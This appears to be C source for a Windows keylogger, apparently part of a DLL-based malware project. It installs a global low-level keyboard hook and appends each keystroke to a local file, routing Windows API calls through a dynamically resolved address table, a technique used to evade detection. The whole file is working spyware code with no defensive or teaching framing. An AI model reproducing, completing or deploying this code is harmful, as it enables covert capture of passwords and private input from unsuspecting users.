#include "address_table.h"


#ifndef KEYLOGGER_H
#define KEYLOGGER_H
#endif

#pragma once
extern ADDRESS_TABLE GLOBAL_ADDRESS_TABLE;


HOOKPROC ProcessKeystroke(int code, WPARAM wParam, LPARAM lParam){
    DWORD virtualKeyCode = ((KBDLLHOOKSTRUCT*)lParam)->vkCode;
    FILE *filePointer = GLOBAL_ADDRESS_TABLE._fopen("keystrokes.txt", "a+");
    if (filePointer != NULL){
        GLOBAL_ADDRESS_TABLE._fprintf(filePointer, "%c", GLOBAL_ADDRESS_TABLE._MapVirtualKeyA(virtualKeyCode, 2)); // MAPVK_VK_TO_CHAR
        GLOBAL_ADDRESS_TABLE._fclose(filePointer);
    }
    return 0;
}

LPTHREAD_START_ROUTINE Keylogger(MSG *msg, BOOL* runThread){
    //printf("Keylogging started... tracking keystrokes");

    HHOOK hookHandle = (GLOBAL_ADDRESS_TABLE._SetWindowsHookEx(13,  (HOOKPROC) ProcessKeystroke, NULL, 0)); //WH_KEYBOARD_LL
    if (hookHandle == NULL){
        //printf("Failed to install hook handle.");
        return  (LPTHREAD_START_ROUTINE) 1;
    }
    while (GLOBAL_ADDRESS_TABLE._GetMessage( msg, NULL, 0, 0)) {
        GLOBAL_ADDRESS_TABLE._TranslateMessage(msg);
        GLOBAL_ADDRESS_TABLE._DispatchMessage(msg);
    }
    return (LPTHREAD_START_ROUTINE) 0;
}
int DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved);
